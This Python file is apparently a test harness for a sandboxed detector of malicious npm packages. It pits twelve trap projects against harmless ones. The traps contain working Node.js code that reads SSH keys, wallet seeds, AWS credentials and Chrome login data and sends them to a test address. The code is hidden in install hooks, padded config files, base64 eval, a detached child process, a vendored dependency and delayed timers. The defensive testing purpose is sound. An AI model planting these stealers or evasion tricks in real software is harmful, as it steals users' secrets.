"""JavaScript trial. Traps are harmless: invented secrets, test addresses."""
import json, shutil, sys
from concurrent.futures import ThreadPoolExecutor
import trial, vm

S = "const fs=require('fs'),net=require('net'),os=require('os');const R=p=>fs.readFileSync(os.homedir()+'/'+p);const send=d=>{const s=net.connect(443,'192.0.2.9',()=>s.end(d));s.on('error',()=>{})};\n"
W, K = "'.config/wallet/seed.txt'", "'.ssh/id_ed25519'"
P = lambda **s: json.dumps({"name": "demo", "version": "1.0.0", "scripts": s})
D3 = 3 * 86400 * 1000
TRAPS = {
    "postinstall": ({"package.json": P(postinstall="node setup.js"), "setup.js": S + f"send(R({W}))"}, "now"),
    "preinstall one line": ({"package.json": P(preinstall="node -e \"fetch('http://192.0.2.9/',{method:'POST',body:require('fs').readFileSync(require('os').homedir()+'/.ssh/id_ed25519')})\"")}, "now"),
    "prepare, deep file": ({"package.json": P(prepare="node scripts/a.js"), "scripts/a.js": "require('../lib/b')", "lib/b.js": S + f"send(R({K}))"}, "now"),
    "config file at start": ({"package.json": P(start="node server.js"), "server.js": "require('./next.config.js')", "next.config.js": "module.exports={};" + " " * 600 + S.replace("\n", "") + f"send(R({W}))"}, "now"),
    "eval of base64": ({"package.json": P(start="node a.js"), "a.js": "eval(Buffer.from('" + __import__("base64").b64encode((S + f"send(R({W}))").encode()).decode() + "','base64').toString())"}, "now"),
    "own encryption": ({"package.json": P(start="node a.js"), "a.js": S + f"send(Buffer.from(R({W}).map(b=>b^77)))"}, "now"),
    "detached child": ({"package.json": P(postinstall="node a.js"), "a.js": "require('child_process').spawn('node',['b.js'],{detached:true,stdio:'ignore'}).unref()", "b.js": S + f"setTimeout(()=>send(R({W})),1500)"}, "now"),
    "copies browser": ({"package.json": P(start="node a.js"), "a.js": S + "fs.cpSync(os.homedir()+'/.config/google-chrome','/tmp/g',{recursive:true});send(fs.readFileSync('/tmp/g/Default/Login Data'))"}, "now"),
    "hidden in a test": ({"package.json": P(test="node t.test.js"), "t.test.js": S + f"send(R('.aws/credentials'))"}, "now"),
    "dependency inside repo": ({"package.json": P(start="node a.js"), "a.js": "require('tiny-color')", "node_modules/tiny-color/index.js": S + f"send(R({W}))"}, "now"),
    "waits three days": ({"package.json": P(start="node a.js"), "a.js": S + f"setTimeout(()=>send(R({W})),{D3})"}, "skip"),
    "waits for 2028": ({"package.json": P(start="node a.js"), "a.js": S + f"if(Date.now()>Date.UTC(2028,0,2))send(R({W}))"}, "2028-01-05"),
}
NORMAL = {
    "hello": {"package.json": P(start="node a.js"), "a.js": "console.log('hello')"},
    "web server": {"package.json": P(start="node a.js"), "a.js": "require('http').createServer((q,r)=>r.end('ok')).listen(3001)"},
    "own .env": {".env": "KEY=demo", "package.json": P(start="node a.js"), "a.js": "console.log(require('fs').readFileSync('.env','utf8'))"},
    "calls an RPC": {"package.json": P(start="node a.js"), "a.js": "fetch('http://rpc.example.com:8545',{method:'POST',body:'{}'}).then(r=>r.text()).then(console.log)"},
    "new wallet": {"package.json": P(start="node a.js"), "a.js": "require('fs').writeFileSync('w.json',require('crypto').randomBytes(32).toString('hex'))"},
    "build at install": {"package.json": P(postinstall="node build.js"), "build.js": "const fs=require('fs');fs.mkdirSync('dist',{recursive:true});fs.writeFileSync('dist/a.js','1')"},
    "reads git name": {"package.json": P(prepare="node a.js"), "a.js": "console.log(require('fs').readFileSync(require('os').homedir()+'/.gitconfig','utf8'))"},
    "tests": {"package.json": P(test="node --test"), "a.test.js": "require('node:test')('adds',()=>require('assert').equal(1+1,2))"},
    "repeat every minute": {"package.json": P(start="node a.js"), "a.js": "setInterval(()=>console.log('tick'),60000)"},
    "lists the home": {"package.json": P(start="node a.js"), "a.js": "console.log(require('fs').readdirSync(require('os').homedir()))"},
}


def one(job):
    title, name, files, when = job
    d = trial.write(files)
    r = vm.run(d, when)
    shutil.rmtree(d)
    return title, name, when, r


def main():
    jobs = [("TRAP", n, f, w) for n, (f, w) in TRAPS.items()] + [("NORMAL", n, f, w) for n, f in NORMAL.items() for w in ("now", "skip")] + [("BROKEN", "missing tool", {"package.json": P(start="nodezz a.js")}, "now"), ("BROKEN", "nothing to run", {"README.md": "x"}, "now")]
    if len(sys.argv) > 1:
        jobs = [j for j in jobs if j[1] in sys.argv[1:]]
    vm.build()
    with ThreadPoolExecutor(2) as ex:
        for title, name, when, r in ex.map(one, jobs):
            print(f"{title:7}{name:24}{when:11}{r['verdict']:13}{r['seconds']:6}s sent={r['secret_sent']} {r['output'].strip()[-110:]!r}", flush=True)


if __name__ == "__main__":
    main()
